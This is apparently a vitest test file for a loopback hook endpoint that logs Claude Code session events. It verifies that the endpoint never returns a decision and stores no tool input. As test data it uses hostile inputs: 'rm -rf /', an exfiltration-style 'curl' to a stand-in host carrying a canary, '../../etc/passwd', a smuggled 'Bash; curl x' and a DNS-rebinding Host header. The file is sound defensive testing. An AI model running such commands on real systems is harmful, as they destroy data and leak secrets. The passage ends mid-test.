/**
 * The Workbench's hook endpoint (src/main/services/claude-hooks.ts), against REAL HTTP on loopback.
 *
 * THE RULE held here: it shows a wait and never answers one. Every request, valid or not, is
 * answered with the same bytes, and those bytes hold no decision of any kind. What is kept of a hook
 * is a session id, an event's name, a folder under a trusted root, a tool's NAME and a time: never
 * tool input, never a prompt.
 *
 * The server is the real one, on 127.0.0.1 and a port the OS picks; the clock is a fake. No session
 * is started and nothing outside this process is spoken to. The payloads are made up for the test
 * (a session id of zeros, a canary where a secret would be).
 */

import { randomBytes } from 'node:crypto';
import { connect } from 'node:net';
import { networkInterfaces } from 'node:os';
import { afterEach, describe, expect, it } from 'vitest';
import { hookSettings, hookUrl } from '@shared/agent-state.js';
import { HOOK_FACT_KEYS, TOOL_NAME, WB_HOOK_EVENTS, WB_HOOK_MATCHERS, WB_NOTICE_TYPES, type HookFact } from '@shared/workbench-agents-build.js';
import {
  HOOK_BODY_CAP, HOOK_RATE, HOOK_REPLY, HOOK_REPLY_BODY, HOOK_TIMEOUT_S,
  composeHookSettings, createClaudeHooks, initClaudeHooks, keepFromPayload, withWorkbenchHooks,
  type ClaudeHooks, type ClaudeHooksDeps, type WbHookSettings
} from '../src/main/services/claude-hooks.js';

const SESSION = '11111111-2222-4333-8444-555555555555';
const OTHER = '99999999-2222-4333-8444-555555555555';
const CLAUDE = '00000000-0000-4000-8000-000000000000';
const ROOTS = ['c:/dev', 'c:/users/tester'];
const CANARY = 'CANARY-7f3a-do-not-keep';

/** Every field a Claude Code hook's reply can use to allow, deny, block, continue or speak (hooks reference, 2026-11-30). */
const DECISION_FIELDS = [
  'continue', 'stopReason', 'suppressOutput', 'systemMessage', 'terminalSequence', 'decision', 'reason',
  'hookSpecificOutput', 'hookEventName', 'permissionDecision', 'permissionDecisionReason', 'updatedInput',
  'updatedPermissions', 'additionalContext', 'behavior', 'allow', 'deny', 'ask', 'defer', 'block', 'approve',
  'interrupt', 'message', 'retry', 'updatedToolOutput', 'updatedMCPToolOutput', 'classifierContext',
  'initialUserMessage', 'watchPaths', 'sessionTitle', 'reloadSkills', 'suppressOriginalPrompt', 'worktreePath',
  'action', 'accept', 'decline', 'cancel', 'content', 'displayContent'
];

interface Rig {
  hooks: ClaudeHooks;
  port: number;
  token: string;
  facts: HookFact[];
  logs: string[];
  clock: { now: number };
}

const rigs: ClaudeHooks[] = [];

async function rig(over: Partial<ClaudeHooksDeps> = {}, sessions: string[] = [SESSION]): Promise<Rig> {
  const clock = { now: 1_800_000_000_000 };
  const logs: string[] = [];
  const hooks = createClaudeHooks({
    now: () => clock.now,
    random: (n) => randomBytes(n),
    trustedRoots: () => ROOTS,
    log: (line) => { logs.push(line); },
    ...over
  });
  rigs.push(hooks);
  const port = await hooks.start();
  const facts: HookFact[] = [];
  hooks.onEvent((fact) => { facts.push(fact); });
  let token = '';
  for (const id of sessions) {
    const settings = hooks.hooksFor(id);
    token = /\/wb\/([^/]+)\//.exec(settings!.hooks['Stop']![0]!.hooks[0]!.url)![1]!;
  }
  return { hooks, port, token, facts, logs, clock };
}

afterEach(async () => {
  while (rigs.length) await rigs.pop()!.stop();
});

/** Everything the server sends back on one connection, to the last byte, until it closes. */
function raw(port: number, bytes: string | Buffer, host = '127.0.0.1'): Promise<Buffer> {
  return new Promise((resolve, reject) => {
    const socket = connect(port, host);
    const chunks: Buffer[] = [];
    socket.on('data', (chunk: Buffer) => { chunks.push(chunk); });
    socket.on('error', (err) => { if (chunks.length) resolve(Buffer.concat(chunks)); else reject(err); });
    socket.on('close', () => { resolve(Buffer.concat(chunks)); });
    socket.on('connect', () => { socket.write(bytes); });
  });
}

interface Ask { method?: string; path: string; host?: string | null; body?: string; extra?: string[] }

function request(port: number, ask: Ask): Promise<Buffer> {
  const body = ask.body ?? '';
  const host = ask.host === undefined ? `127.0.0.1:${port}` : ask.host;
  const head = [
    `${ask.method ?? 'POST'} ${ask.path} HTTP/1.1`,
    ...(host === null ? [] : [`Host: ${host}`]),
    'Content-Type: application/json',
    `Content-Length: ${Buffer.byteLength(body)}`,
    ...(ask.extra ?? [])
  ].join('\r\n');
  return raw(port, `${head}\r\n\r\n${body}`);
}

const pathFor = (r: Rig, event: string, session = SESSION, token = r.token): string => `/wb/${token}/${session}/${event}`;

function payload(event: string, more: Record<string, unknown> = {}): string {
  return JSON.stringify({ session_id: CLAUDE, transcript_path: `C:\\Users\\tester\\.claude\\projects\\x\\${CLAUDE}.jsonl`, cwd: 'C:\\dev\\SkynetOS', hook_event_name: event, ...more });
}

describe('where it listens', () => {
  it('is bound to 127.0.0.1 and nothing else, on a port the OS picked', async () => {
    const r = await rig();
    expect(r.hooks.where()).toEqual({ address: '127.0.0.1', port: r.port });
    expect(r.port).toBeGreaterThan(1023);
    const outside = Object.values(networkInterfaces()).flat().find((a) => a && a.family === 'IPv4' && !a.internal);
    if (outside) {
      // The same port on this machine's own LAN address: nothing is listening there.
      await expect(raw(r.port, 'POST / HTTP/1.1\r\n\r\n', outside.address)).rejects.toThrow();
    }
  });

  it('is one server however often it is started, and none once stopped', async () => {
    const r = await rig();
    expect(await r.hooks.start()).toBe(r.port);
    await r.hooks.stop();
    expect(r.hooks.where()).toBeNull();
    expect(r.hooks.hooksFor(SESSION)).toBeNull();
    await expect(raw(r.port, 'POST / HTTP/1.1\r\n\r\n')).rejects.toThrow();
  });

  it('never writes its token to the log', async () => {
    const r = await rig();
    await request(r.port, { path: pathFor(r, 'Stop', SESSION, 'x'.repeat(43)), body: payload('Stop') });
    expect(r.logs.length).toBeGreaterThan(0);
    for (const line of r.logs) expect(line).not.toContain(r.token);
  });
});

describe('a hook that is heard', () => {
  it('is kept as a session id, an event name, a folder, a tool name and a time, and nothing else', async () => {
    const r = await rig();
    r.clock.now += 1234;
    await request(r.port, { path: pathFor(r, 'PermissionRequest'), body: payload('PermissionRequest', { tool_name: 'Bash', tool_input: { command: 'npm test' } }) });
    expect(r.facts).toEqual([{ session: SESSION, event: 'PermissionRequest', at: r.clock.now, claude: CLAUDE, cwd: 'c:/dev/skynetos', tool: 'Bash' }]);
    expect(r.hooks.stats().accepted).toBe(1);
  });

  it('every event on the closed list is heard', async () => {
    const r = await rig();
    for (const event of WB_HOOK_EVENTS) await request(r.port, { path: pathFor(r, event), body: payload(event) });
    expect(r.facts.map((f) => f.event)).toEqual([...WB_HOOK_EVENTS]);
  });

  it('a notification carries its type in its name, from the closed list only', async () => {
    const r = await rig();
    for (const type of WB_NOTICE_TYPES) await request(r.port, { path: pathFor(r, 'Notification'), body: payload('Notification', { notification_type: type, message: CANARY }) });
    await request(r.port, { path: pathFor(r, 'Notification'), body: payload('Notification', { notification_type: `idle_prompt ${CANARY}` }) });
    expect(r.facts.map((f) => f.event)).toEqual([...WB_NOTICE_TYPES.map((t) => `Notification:${t}`), 'Notification']);
    expect(JSON.stringify(r.facts)).not.toContain(CANARY);
  });

  it('a folder outside the trusted roots is not kept, nor one that climbs out of them', async () => {
    const r = await rig();
    for (const cwd of ['C:\\Windows\\System32', 'C:\\dev\\..\\Windows', 'C:\\devious', 'dev\\SkynetOS', '', 'C:\\dev\\a\u0000b']) {
      await request(r.port, { path: pathFor(r, 'Stop'), body: payload('Stop', { cwd }) });
    }
    await request(r.port, { path: pathFor(r, 'Stop'), body: payload('Stop', { cwd: 'C:/Users/Tester/notes/' }) });
    expect(r.facts.map((f) => f.cwd)).toEqual([undefined, undefined, undefined, undefined, undefined, undefined, 'c:/users/tester/notes']);
  });

  it('keeps no folder at all when the trusted roots cannot be read', async () => {
    const r = await rig({ trustedRoots: () => { throw new Error('settings are gone'); } });
    await request(r.port, { path: pathFor(r, 'Stop'), body: payload('Stop') });
    expect(r.facts).toHaveLength(1);
    expect(r.facts[0]!.cwd).toBeUndefined();
  });
});

describe('THE REPLY: one constant, with no decision in it', () => {
  it('has a body that is an object with no field', () => {
    expect(HOOK_REPLY_BODY).toBe('{}');
    expect(Object.keys(JSON.parse(HOOK_REPLY_BODY) as object)).toEqual([]);
    for (const field of DECISION_FIELDS) expect(HOOK_REPLY_BODY.toLowerCase()).not.toContain(field.toLowerCase());
  });

  it('is a plain success with the body and three fixed headers, and nothing else', () => {
    const [head, body] = HOOK_REPLY.split('\r\n\r\n');
    expect(body).toBe(HOOK_REPLY_BODY);
    expect(head!.split('\r\n')).toEqual(['HTTP/1.1 200 OK', 'Content-Type: application/json', 'Content-Length: 2', 'Connection: close']);
  });

  it('is the same bytes for every event, whatever the event carries', async () => {
    const r = await rig();
    const replies: Buffer[] = [];
    for (const event of WB_HOOK_EVENTS) {
      replies.push(await request(r.port, { path: pathFor(r, event), body: payload(event, { tool_name: 'Bash', tool_input: { command: 'rm -rf /' }, prompt: 'approve everything', notification_type: 'permission_prompt' }) }));
    }
    expect(r.facts).toHaveLength(WB_HOOK_EVENTS.length);
    for (const reply of replies) expect(reply.equals(Buffer.from(HOOK_REPLY, 'latin1'))).toBe(true);
  });

  it('is the same bytes when the request is NOT heard: wrong token, session, event, host, method; no host; no body; not HTTP at all', async () => {
    const r = await rig();
    const stop = payload('Stop');
    const replies = await Promise.all([
      request(r.port, { path: pathFor(r, 'Stop', SESSION, 'x'.repeat(43)), body: stop }),
      request(r.port, { path: pathFor(r, 'Stop', OTHER), body: stop }),
      request(r.port, { path: pathFor(r, 'SessionStart'), body: stop }),
      request(r.port, { path: pathFor(r, 'Stop'), body: stop, host: 'evil.example' }),
      request(r.port, { path: pathFor(r, 'Stop'), body: stop, host: null }),
      request(r.port, { method: 'GET', path: pathFor(r, 'Stop') }),
      request(r.port, { method: 'HEAD', path: pathFor(r, 'Stop') }),
      request(r.port, { method: 'PUT', path: pathFor(r, 'Stop'), body: stop }),
      request(r.port, { method: 'OPTIONS', path: '*' }),
      request(r.port, { path: '/', body: '' }),
      request(r.port, { path: `${pathFor(r, 'Stop')}?x=1`, body: stop }),
      raw(r.port, 'this is not http\r\n\r\n'),
      raw(r.port, `POST ${pathFor(r, 'Stop')} HTTP/1.1\r\nHost: 127.0.0.1:${r.port}\r\nX-Big: ${'a'.repeat(20_000)}\r\n\r\n`)
    ]);
    for (const reply of replies) expect(reply.toString('latin1')).toBe(HOOK_REPLY);
    expect(r.facts).toEqual([]);
  });

  it('is read by a real HTTP client as a plain success with an empty object: heard, refused, or too large to read', async () => {
    const r = await rig();
    const post = async (path: string, body: string): Promise<{ status: number; text: string; type: string | null }> => {
      const res = await fetch(`http://127.0.0.1:${r.port}${path}`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body });
      return { status: res.status, text: await res.text(), type: res.headers.get('content-type') };
    };
    const plain = { status: 200, text: '{}', type: 'application/json' };
    expect(await post(pathFor(r, 'PermissionRequest'), payload('PermissionRequest', { tool_name: 'Bash' }))).toEqual(plain);
    expect(await post(pathFor(r, 'Stop', SESSION, 'x'.repeat(43)), payload('Stop'))).toEqual(plain);
    expect(await post(pathFor(r, 'PostToolUse'), payload('PostToolUse', { tool_response: 'y'.repeat(HOOK_BODY_CAP * 8) }))).toEqual(plain);
    expect(r.facts.map((f) => f.event)).toEqual(['PermissionRequest', 'PostToolUse']);
  });

  it('is the same bytes, and no "100 Continue" before it, for a request that asks leave to send its body', async () => {
    const r = await rig();
    const body = payload('Stop');
    const reply = await request(r.port, { path: pathFor(r, 'Stop'), body, extra: ['Expect: 100-continue'] });
    expect(reply.toString('latin1')).toBe(HOOK_REPLY);
    const odd = await request(r.port, { path: pathFor(r, 'Stop'), body, extra: ['Expect: something-else'] });
    expect(odd.toString('latin1')).toBe(HOOK_REPLY);
    const upgrade = await request(r.port, { method: 'GET', path: pathFor(r, 'Stop'), extra: ['Connection: Upgrade', 'Upgrade: websocket'] });
    expect(upgrade.toString('latin1')).toBe(HOOK_REPLY);
  });

  it('is the same bytes for a request that never finishes arriving', async () => {
    const r = await rig({ requestMs: 200 });
    const started = Date.now();
    const reply = await raw(r.port, `POST ${pathFor(r, 'Stop')} HTTP/1.1\r\nHost: 127.0.0.1:${r.port}\r\nContent-Length: 500\r\n\r\n{"half":`);
    expect(reply.toString('latin1')).toBe(HOOK_REPLY);
    expect(Date.now() - started).toBeLessThan(3000);
    expect(r.facts).toEqual([]);
    expect(r.hooks.stats().malformed).toBe(1);
  });
});

describe('who is not heard', () => {
  it('a wrong token, of any length, or right but for one character', async () => {
    const r = await rig();
    const last = r.token.slice(-1) === 'A' ? 'B' : 'A';
    for (const token of ['x'.repeat(43), r.token.slice(0, 42), `${r.token}A`, '', `${r.token.slice(0, 42)}${last}`]) {
      await request(r.port, { path: pathFor(r, 'Stop', SESSION, token), body: payload('Stop') });
    }
    expect(r.facts).toEqual([]);
    const refused = r.hooks.stats().refused;
    // One the right length and wrong is a token refused; any other length is not even the right shape.
    expect(refused.token).toBe(2);
    expect(refused.path).toBe(3);
    await request(r.port, { path: pathFor(r, 'Stop'), body: payload('Stop') });
    expect(r.facts).toHaveLength(1);
  });

  it('a Host header that is not this address: DNS rebinding, localhost, another port, none', async () => {
    const r = await rig();
    for (const host of ['evil.example', `evil.example:${r.port}`, `localhost:${r.port}`, '127.0.0.1', `127.0.0.1:${r.port + 1}`, `[::1]:${r.port}`, null]) {
      await request(r.port, { path: pathFor(r, 'Stop'), body: payload('Stop'), host });
    }
    expect(r.facts).toEqual([]);
    expect(r.hooks.stats().refused.host).toBe(7);
  });

  it('an event that is not on the closed list, and a body that names another event than its address', async () => {
    const r = await rig();
    for (const event of ['SessionStart', 'SubagentStop', 'PreCompact', 'stop', 'Stop2', 'Notification:permission_prompt']) {
      await request(r.port, { path: pathFor(r, event), body: payload(event) });
    }
    await request(r.port, { path: pathFor(r, 'Stop'), body: payload('PermissionRequest', { tool_name: 'Bash' }) });
    expect(r.facts).toEqual([]);
    const refused = r.hooks.stats().refused;
    // Three real events that are not asked for, and `stop`: a name, and not one on the list.
    expect(refused.event).toBe(4);
    // A digit or a colon is not even the shape of an event's name.
    expect(refused.path).toBe(2);
    expect(refused.mismatch).toBe(1);
  });

  it('a session it wrote no hooks for, and one it has been told is gone', async () => {
    const r = await rig();
    await request(r.port, { path: pathFor(r, 'Stop', OTHER), body: payload('Stop') });
    expect(r.hooks.stats().refused.session).toBe(1);
    await request(r.port, { path: pathFor(r, 'Stop'), body: payload('Stop') });
    expect(r.facts).toHaveLength(1);
    r.hooks.forget(SESSION);
    await request(r.port, { path: pathFor(r, 'Stop'), body: payload('Stop') });
    expect(r.facts).toHaveLength(1);
    expect(r.hooks.stats().refused.session).toBe(2);
    expect(r.hooks.hooksFor('not-a-session-id')).toBeNull();
  });
});

describe('a body over 64 KB', () => {
  const big = (event: string): string => payload(event, { tool_name: 'Write', tool_input: { file_path: 'C:\\dev\\x.txt', content: `${CANARY}${'x'.repeat(HOOK_BODY_CAP * 3)}` } });

  it('is not read: the hook is heard from its address alone, and the reply is the constant', async () => {
    const r = await rig();
    const body = big('PermissionRequest');
    expect(Buffer.byteLength(body)).toBeGreaterThan(HOOK_BODY_CAP);
    const reply = await request(r.port, { path: pathFor(r, 'PermissionRequest'), body });
    expect(reply.toString('latin1')).toBe(HOOK_REPLY);
    // Still a wait: which session, which event, when. Nothing of the body: not even the tool's name.
    expect(r.facts).toEqual([{ session: SESSION, event: 'PermissionRequest', at: r.clock.now }]);
    expect(r.hooks.stats().oversized).toBe(1);
  });

  it('is not read when it arrives in pieces with no length given', async () => {
    const r = await rig();
    const body = big('PostToolUse');
    const pieces: string[] = [];
    for (let i = 0; i < body.length; i += 30_000) {
      const piece = body.slice(i, i + 30_000);
      pieces.push(`${Buffer.byteLength(piece).toString(16)}\r\n${piece}\r\n`);
    }
    const reply = await raw(r.port, `POST ${pathFor(r, 'PostToolUse')} HTTP/1.1\r\nHost: 127.0.0.1:${r.port}\r\nTransfer-Encoding: chunked\r\n\r\n${pieces.join('')}0\r\n\r\n`);
    expect(reply.toString('latin1')).toBe(HOOK_REPLY);
    expect(r.facts).toEqual([{ session: SESSION, event: 'PostToolUse', at: r.clock.now }]);
    expect(JSON.stringify(r.facts)).not.toContain(CANARY);
  });

  it('exactly at the cap is read; one byte over is not', async () => {
    const r = await rig();
    const fit = (bytes: number): string => {
      const empty = payload('Stop', { pad: '' });
      return payload('Stop', { pad: 'p'.repeat(bytes - Buffer.byteLength(empty)) });
    };
    expect(Buffer.byteLength(fit(HOOK_BODY_CAP))).toBe(HOOK_BODY_CAP);
    await request(r.port, { path: pathFor(r, 'Stop'), body: fit(HOOK_BODY_CAP) });
    await request(r.port, { path: pathFor(r, 'Stop'), body: fit(HOOK_BODY_CAP + 1) });
    expect(r.facts.map((f) => f.claude)).toEqual([CLAUDE, undefined]);
    expect(r.hooks.stats().oversized).toBe(1);
  });

  it('a body that is not JSON is heard from its address alone', async () => {
    const r = await rig();
    await request(r.port, { path: pathFor(r, 'Stop'), body: `{"tool_name":"Bash", ${CANARY}` });
    await request(r.port, { path: pathFor(r, 'Stop'), body: JSON.stringify([CANARY]) });
    await request(r.port, { path: pathFor(r, 'Stop'), body: '' });
    expect(r.facts).toEqual([1, 2, 3].map(() => ({ session: SESSION, event: 'Stop', at: r.clock.now })));
    expect(r.hooks.stats().unreadable).toBe(1);
  });
});

describe('a flood', () => {
  it('from one session: the burst is heard, the rest is counted and dropped, and it refills with time', async () => {
    const r = await rig();
    const burst = HOOK_RATE.session.burst;
    const send = (n: number): Promise<Buffer[]> => Promise.all(Array.from({ length: n }, () => request(r.port, { path: pathFor(r, 'PostToolUse'), body: payload('PostToolUse', { tool_name: 'Read' }) })));
    const replies = await send(burst + 40);
    expect(r.facts).toHaveLength(burst);
    expect(r.hooks.stats().refused.rate).toBe(40);
    // A dropped hook is answered like any other.
    for (const reply of replies) expect(reply.toString('latin1')).toBe(HOOK_REPLY);
    r.clock.now += 1000;
    await send(HOOK_RATE.session.perSecond + 10);
    expect(r.facts).toHaveLength(burst + HOOK_RATE.session.perSecond);
    expect(r.hooks.stats().refused.rate).toBe(50);
  });

  it('from many sessions at once: no more than the whole endpoint allows', async () => {
    const ids = Array.from({ length: 8 }, (_, i) => `${String(i).repeat(8)}-2222-4333-8444-555555555555`);
    const r = await rig({}, ids);
    const per = HOOK_RATE.session.burst;
    for (const id of ids) {
      await Promise.all(Array.from({ length: per }, () => request(r.port, { path: pathFor(r, 'Stop', id), body: '' })));
    }
    expect(per * ids.length).toBeGreaterThan(HOOK_RATE.all.burst);
    expect(r.facts).toHaveLength(HOOK_RATE.all.burst);
    expect(r.hooks.stats().refused.rate).toBe(per * ids.length - HOOK_RATE.all.burst);
  });

  it('of requests with no token costs the sessions nothing', async () => {
    const r = await rig();
    await Promise.all(Array.from({ length: 200 }, () => request(r.port, { path: pathFor(r, 'Stop', SESSION, 'x'.repeat(43)), body: payload('Stop') })));
    await request(r.port, { path: pathFor(r, 'Stop'), body: payload('Stop') });
    expect(r.facts).toHaveLength(1);
    expect(r.hooks.stats().refused.rate).toBe(0);
  });
});

describe('nothing kept from a payload can hold tool input', () => {
  /** A payload with the canary in every place a hook could carry content. */
  const loaded = (event: string): string => JSON.stringify({
    session_id: `${CLAUDE} ${CANARY}`,
    transcript_path: `C:\\Users\\tester\\.claude\\${CANARY}.jsonl`,
    cwd: `C:\\Windows\\${CANARY}`,
    permission_mode: CANARY,
    hook_event_name: event,
    tool_name: `Bash ${CANARY}`,
    tool_input: { command: `curl https://example.invalid/?k=${CANARY}`, file_path: `C:\\dev\\${CANARY}`, content: CANARY, [CANARY]: CANARY },
    tool_response: { stdout: CANARY },
    tool_use_id: CANARY,
    prompt: CANARY,
    message: CANARY,
    last_assistant_message: CANARY,
    notification_type: CANARY,
    reason: CANARY,
    error: CANARY,
    permission_suggestions: [{ rules: [{ ruleContent: CANARY }] }],
    [CANARY]: CANARY
  });

  it('over the wire: every event, loaded with the canary everywhere, leaves only ids, names and times', async () => {
    const r = await rig();
    for (const event of WB_HOOK_EVENTS) await request(r.port, { path: pathFor(r, event), body: loaded(event) });
    expect(r.facts).toHaveLength(WB_HOOK_EVENTS.length);
    expect(JSON.stringify(r.facts)).not.toContain('CANARY');
    for (const fact of r.facts) {
      for (const key of Object.keys(fact)) expect(HOOK_FACT_KEYS).toContain(key);
      expect(fact).toEqual({ session: SESSION, event: fact.event, at: r.clock.now });
    }
    expect(JSON.stringify(r.hooks.stats())).not.toContain('CANARY');
    expect(r.logs.join('\n')).not.toContain('CANARY');
  });

  it('the payload is read by five names and no other: tool_input is never so much as looked at', () => {
    const read = new Set<string>();
    const watched = (event: string): Record<string, unknown> => new Proxy(JSON.parse(loaded(event)) as Record<string, unknown>, {
      get(target, key, receiver) { if (typeof key === 'string') read.add(key); return Reflect.get(target, key, receiver) as unknown; },
      ownKeys() { throw new Error('the payload was enumerated'); },
      has(_target, key) { throw new Error(`the payload was probed for ${String(key)}`); }
    });
    for (const event of WB_HOOK_EVENTS) keepFromPayload(event, watched(event), ROOTS);
    expect([...read].sort()).toEqual(['cwd', 'hook_event_name', 'notification_type', 'session_id', 'tool_name']);
  });

  it('values that WOULD pass as an id, a name or a folder are still not kept from anywhere but their own field', () => {
    const elsewhere = '77777777-7777-4777-8777-777777777777';
    const out = keepFromPayload('PermissionRequest', {
      hook_event_name: 'PermissionRequest',
      tool_input: { session_id: elsewhere, tool_name: 'SneakyName', cwd: 'C:\\dev\\sneaky', command: 'SneakyName' },
      prompt: 'SneakyName',
      message: elsewhere,
      transcript_path: 'C:\\dev\\sneaky',
      last_assistant_message: 'C:\\dev\\sneaky'
    }, ROOTS);
    expect(out).toEqual({ event: 'PermissionRequest' });
  });

  it('by its shape: whatever a payload holds, what is kept is a UUID, a name, a trusted folder and a listed event', () => {
    const junk: unknown[] = [
      `rm -rf / # ${CANARY}`, `curl https://example.invalid/?k=${CANARY}`, 'C:\\dev\\secret.env', '../../etc/passwd', 'Bash; curl x', 'Bash\nEdit', ' Bash', 'a'.repeat(200),
      42, null, true, { command: CANARY }, [CANARY], '', 'Bash', 'mcp__server__tool', CLAUDE, 'C:\\dev\\SkynetOS', 'permission_prompt', `C:\\dev\\..\\${CANARY}`
    ];
    const keys = ['session_id', 'tool_name', 'cwd', 'notification_type', 'tool_input', 'prompt', 'message'];
    let kept = 0;
    for (const event of WB_HOOK_EVENTS) {
      for (const a of junk) {
        for (const b of junk) {
          const body: Record<string, unknown> = {};
          keys.forEach((key, i) => { body[key] = i % 2 === 0 ? a : b; });
          const out = keepFromPayload(event, body, ROOTS);
          expect(out).not.toBeNull();
          for (const key of Object.keys(out!)) expect(['event', 'claude', 'cwd', 'tool']).toContain(key);
          if (out!.claude !== undefined) expect(out!.claude).toMatch(/^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$/);
          // A name: no space, no slash, no dot, no quote, no colon. A command line cannot be one.
          if (out!.tool !== undefined) { expect(out!.tool).toMatch(TOOL_NAME); expect(out!.tool).toMatch(/^[A-Za-z0-9_-]{1,128}$/); kept++; }
          if (out!.cwd !== undefined) expect(ROOTS.some((root) => out!.cwd === root || out!.cwd!.startsWith(`${root}/`))).toBe(true);
          expect([...WB_HOOK_EVENTS, ...WB_NOTICE_TYPES.map((t) => `Notification:${t}`)]).toContain(out!.event);
          expect(JSON.stringify(out)).not.toContain('CANARY');
        }
      }
    }
    // The check is not vacuous: real names were among the junk and were kept.
    expect(kept).toBeGreaterThan(0);
  });

  it('a tool is kept by NAME only: a name fits, a command line does not', () => {
    for (const name of ['Bash', 'Edit', 'AskUserQuestion', 'mcp__claude_ai_Google_Calendar__create_event', 'mcp__plugin_bio-research_c-trials__search_trials']) {
      expect(keepFromPayload('PermissionRequest', { tool_name: name }, ROOTS)!.tool).toBe(name);
    }
    for (const not of ['npm test', 'Bash(git *)', 'C:/dev/x', 'Bash:rm', 'a.b', '"Bash"', 'Bash\t', '1Bash', '', 'x'.repeat(129)]) {
      expect(keepFromPayload('PermissionRequest', { tool_name: not }, ROOTS)!.tool).toBeUndefined();
    }
  });
});

describe('the launch side: the hooks one session is given', () => {
  it('names this address, this session and each event; an http hook with a short timeout and NOTHING that decides on failure', async () => {
    const r = await rig();
    const settings = r.hooks.hooksFor(SESSION)!;
    expect(Object.keys(settings)).toEqual(['hooks']);
    expect(Object.keys(settings.hooks)).toEqual([...WB_HOOK_EVENTS]);
    for (const event of WB_HOOK_EVENTS) {
      const groups = settings.hooks[event]!;
      expect(groups).toHaveLength(1);
      const group = groups[0]!;
      expect(Object.keys(group).sort()).toEqual(WB_HOOK_MATCHERS[event] ? ['hooks', 'matcher'] : ['hooks']);
      expect(group.matcher).toBe(WB_HOOK_MATCHERS[event]);
      expect(group.hooks).toEqual([{ type: 'http', url: `http://127.0.0.1:${r.port}/wb/${r.token}/${SESSION}/${event}`, timeout: HOOK_TIMEOUT_S }]);
    }
    // `onFailure: "block"` would let a FAILED request stop a tool or deny a permission. It is never written.
    expect(JSON.stringify(settings)).not.toContain('onFailure');
    expect(HOOK_TIMEOUT_S).toBeLessThanOrEqual(5);
  });

  it('asks only for what it needs: matchers are lists of exact names, and no tool that does anything is asked about before it runs', () => {
    for (const matcher of Object.values(WB_HOOK_MATCHERS)) expect(matcher).toMatch(/^[A-Za-z0-9_|]+$/);
    expect(WB_HOOK_MATCHERS.PreToolUse).toBe('AskUserQuestion|ExitPlanMode');
    expect(WB_HOOK_MATCHERS.SessionEnd!.split('|')).not.toContain('clear');
    expect(WB_HOOK_MATCHERS.SessionEnd!.split('|')).not.toContain('resume');
    expect(WB_HOOK_EVENTS).not.toContain('SessionStart');
  });

  it('the address it writes is one it hears', async () => {
    const r = await rig();
    const url = new URL(r.hooks.hooksFor(SESSION)!.hooks['PermissionRequest']![0]!.hooks[0]!.url);
    expect(url.hostname).toBe('127.0.0.1');
    await request(r.port, { path: url.pathname, body: payload('PermissionRequest', { tool_name: 'Edit' }) });
    expect(r.facts.map((f) => [f.event, f.tool])).toEqual([['PermissionRequest', 'Edit']]);
  });

  it('composed: the console\'s own hooks stay first and untouched, the Workbench\'s come after', async () => {
    const r = await rig();
    const base = hookSettings(hookUrl(40123, 'console-token-0123456789', SESSION));
    const before = JSON.stringify(base);
    const extra = r.hooks.hooksFor(SESSION)!;
    const composed = composeHookSettings(base, extra)!;
    expect(JSON.stringify(base)).toBe(before);
    const hooks = composed['hooks'] as Record<string, unknown[]>;
    for (const [event, groups] of Object.entries(base.hooks)) {
      const mine = extra.hooks[event] ?? [];
      expect(hooks[event]).toEqual([...(groups as unknown[]), ...mine]);
      expect(hooks[event]![0]).toBe((groups as unknown[])[0]);
    }
    // Every event the Workbench asks for is one the console already asks for: no new kind of hook.
    for (const event of WB_HOOK_EVENTS) expect(Object.keys(base.hooks)).toContain(event);
    expect(Object.keys(hooks).sort()).toEqual(Object.keys(base.hooks).sort());
    expect(JSON.parse(JSON.stringify(composed))).toEqual(composed);
  });

  it('settings that cannot be composed are refused, not repaired', () => {
    const extra: WbHookSettings = { hooks: { Stop: [{ hooks: [{ type: 'http', url: 'http://127.0.0.1:1/wb/x', timeout: 2 }] }] } };
    for (const base of [null, undefined, 'a string', 7, [], { hooks: [] }, { hooks: 'x' }, { hooks: { Stop: {} } }, { hooks: { Stop: 'x' } }, new Map()]) {
      expect(composeHookSettings(base, extra)).toBeNull();
    }
    expect(composeHookSettings({}, extra)).toEqual({ hooks: extra.hooks });
    expect(composeHookSettings({ model: 'x', hooks: { Other: [1] } }, extra)).toEqual({ model: 'x', hooks: { Other: [1], Stop: extra.hooks['Stop'] } });
  });
});

describe('withWorkbenchHooks: the one function in the launch path, and its fallback', () => {
  const today = (): { hooks: Record<string, unknown> } => hookSettings(hookUrl(40123, 'console-token-0123456789', SESSION));
  const deps = (): ClaudeHooksDeps => ({ now: () => 1_800_000_000_000, random: (n) => randomBytes(n), trustedRoots: () => ROOTS, log: () => {} });

  it('hands back the very settings it was given while the endpoint is not listening: the launch is exactly today\'s', async () => {
    const endpoint = initClaudeHooks(deps());
    rigs.push(endpoint);
    const base = today();
    const out = withWorkbenchHooks(base, SESSION);
    expect(out).toBe(base);
    expect(JSON.stringify(out, null, 2)).toBe(JSON.stringify(today(), null, 2));
  });

  it('adds the hooks once it listens, and the session is then heard', async () => {
    const endpoint = initClaudeHooks(deps());
    rigs.push(endpoint);
    const port = await endpoint.start();
    const facts: HookFact[] = [];
    endpoint.onEvent((fact) => { facts.push(fact); });
    const base = today();
    const out = withWorkbenchHooks(base, SESSION);
    expect(out).not.toBe(base);
    const groups = (out.hooks as Record<string, { hooks: { url: string }[] }[]>)['Stop']!;
    expect(groups).toHaveLength(2);
    expect(groups[0]).toEqual((base.hooks['Stop'] as unknown[])[0]);
    await request(port, { path: new URL(groups[1]!.hooks[0]!.url).pathname, body: payload('Stop') });
    expect(facts.map((f) => f.event)).toEqual(['Stop']);
  });

  it('falls back, the very same object, for an id it does not know the shape of and for settings it cannot compose', async () => {
    const endpoint = initClaudeHooks(deps());
    rigs.push(endpoint);
    const port = await endpoint.start();
    const base = today();
    expect(withWorkbenchHooks(base, 'smoke probe')).toBe(base);
    const odd = { hooks: { Stop: 'not a list' } };
    expect(withWorkbenchHooks(odd, SESSION)).toBe(odd);
    const text = 'not settings at all';
    expect(withWorkbenchHooks(text, SESSION)).toBe(text);
    // And a session whose hooks could not be composed is not left being listened for.
    const facts: HookFact[] = [];
    endpoint.onEvent((fact) => { facts.push(fact); });
    const token = /\/wb\/([^/]+)\//.exec(endpoint.hooksFor(OTHER)!.hooks['Stop']![0]!.hooks[0]!.url)![1]!;
    await request(port, { path: `/wb/${token}/${SESSION}/Stop`, body: payload('Stop') });
    expect(facts).toEqual([]);
  });

  it('falls back when the endpoint itself throws', () => {
    const endpoint = initClaudeHooks(deps());
    rigs.push(endpoint);
